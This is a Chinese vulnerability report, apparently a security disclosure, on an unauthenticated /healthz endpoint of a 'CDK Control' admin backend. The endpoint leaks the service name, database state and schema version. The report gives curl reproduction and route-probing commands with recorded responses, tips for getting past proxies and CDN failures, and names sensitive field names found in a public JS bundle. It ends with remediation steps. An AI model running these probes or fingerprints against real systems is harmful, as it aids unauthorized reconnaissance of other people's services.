# CDK Control 后台 `/healthz` 零鉴权暴露服务标识与内部数据库 schema 版本

## 一、结论

`<CDK Control 后台主机>` 全站业务路由统一被会话中间件拦截（302 → /login、0 字节），
唯独 `GET /healthz` 是**唯一**未纳入中间件的业务 handler。零账号、零 Cookie、零 Token 即可拿到：

```json
{"ok":true,"database":"readable","schemaVersion":"2","status":"ok","service":"cdk-control"}
```

泄露三项内部信息：服务标识 `cdk-control`、数据库可读状态 `readable`、内部 schema 版本 `2`。
`?verbose=1` / `?full=1` 与无参版本逐字节一致（均 91B），**无参数放大面**，危害止于信息维度。

## 二、影响

1. **版本与存储栈定位**：`schemaVersion: "2"` 说明后端用单文件嵌入式库（SQLite 类，属推断）承载业务且做过一次迁移；
   直接告诉验证者「拿库 = 拿单文件」以及该针对哪个 schema 阶段构造字段/SQL 假设。
2. **服务指纹**：`service: cdk-control` + `/healthz` 是该自研后台的稳定指纹，可用于跨目标批量测绘同款部署。
3. **存活/库状态探测桩**：`database: "readable"` 可区分「应用在跑但库挂了」与「应用在跑且库可读」；
   库不可读时写面必然全失败，可避免盲打浪费请求预算。
4. **暴露面标定**：证明该中间件的放行清单是显式枚举而非前缀兜底 → 为「找同类漏配路由」提供搜索范式。

## 三、复现步骤

前置：零账号/零 Cookie/零 Token；`curl` 必须 `--noproxy '*'` 直连（走代理会被改写造成假阴性）；
仅只读 GET；串行 ≥1s。

### 步骤 1：零鉴权直读健康检查（主判据）

```bash
curl -sS -k --noproxy '*' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -D - https://<HOST>/healthz
```

实测响应：

```
HTTP/2 200
content-type: application/json; charset=utf-8
content-length: 91
cache-control: no-store
x-robots-tag: noindex, nofollow, noarchive
cf-cache-status: DYNAMIC

{"ok":true,"database":"readable","schemaVersion":"2","status":"ok","service":"cdk-control"}
```

### 步骤 2：阴性对照（证明属白名单漏配而非全站开放）

```bash
for U in /api /api/status /metrics /status /setup /install /admin /routing-strategy /task-events/snapshot; do
  printf '%-26s ' "$U"
  curl -sS -k --noproxy '*' -o /dev/null -D - "https://<HOST>$U" \
    -w 'code=%{http_code} dl=%{size_download}\n' | grep -iE '^(HTTP/|location:)|code='
  sleep 1
done
```

实测：全部 `HTTP/2 302`、`location: /login`、`content-length: 0`（共探测 25 条候选，无一条 200）。

### 步骤 3：参数面确认（无放大）

```bash
curl -sS -k --noproxy '*' "https://<HOST>/healthz?verbose=1"
curl -sS -k --noproxy '*' "https://<HOST>/healthz?full=1"
```

两次均返回与无参版本逐字节相同的 91 字节 JSON（md5 一致）。

## 四、证据表

| 项 | 值 |
|---|---|
| 入口 | `GET https://<HOST>/healthz` |
| 凭据 | 无（零 Cookie / 零 Authorization） |
| 状态码 | 200 |
| Content-Length | 91 |
| Content-Type | application/json; charset=utf-8 |
| 响应体 | `{"ok":true,"database":"readable","schemaVersion":"2","status":"ok","service":"cdk-control"}` |
| 前置 | curl 必须 `--noproxy '*'` 直连 |
| 同源对照 | 其余 25 条候选路由全 302 → /login（0B） |

## 五、配套确认面（同一 bundle，互补）

- `GET /assets/app.js` → 200 / 98992B / `md5=d5d90c04c42794817bbe3bb788560f9b`，零 Cookie 可读；内含
  `revealPaymentCard`（卡号/有效期/CVV 明文 reveal 契约）、`data-provider-key-action`（上游 apiKey reveal）、
  `proxy_password`、`data-routing-funding-limit`（资金上限）等控制面字段名。
- `/login` 下发 `__Host-cdk_control_preauth`，首段为明文 JSON
  `{"kind":"preauth","csrf":"...","exp":...,"nonce":"...","stage":"password"}`（部分部署还含 username/authVersion）。

## 六、失败时的常见原因

| 现象 | 原因 |
|---|---|
| 000 / TLS 断连 | 走了本地或平台代理 → 加 `--noproxy '*'` |
| 200 但返回 HTML / text-html | SPA 兜底回落，不是真 handler；看 content-type 与 body 是否 JSON |
| 302 → /login | 目标版本已把 `/healthz` 纳入中间件，或该部署无此 handler |
| 502 / 5xx | 命中了 CDN 边缘未回源，换 IP/换解析再试 |
| body 字段比本文少 | 不同构建版本，仍以 `service`/`database`/`schemaVersion` 任一存在判定命中 |

## 七、修复建议

1. 把 `/healthz` 纳入会话中间件，或改为仅监听内网/回环；对外只暴露 `{"ok":true}` 一个布尔字段。
2. 健康检查体去掉 `service`、`schemaVersion`、`database`，改由独立 metrics 端点在内网提供。
3. 若需保留公网探活，增加固定 token 或 mTLS，并做速率限制与来源白名单。
4. 中间件放行清单改为「默认拒绝 + 显式枚举」，CI 加一条测试：遍历路由表，断言除 `/login` 与静态资源外全部返回 302/401。
5. 同步收口 `x-robots-tag` 与 `/robots.txt` 的矛盾（正文禁索引但路径清单不在 robots 中披露）。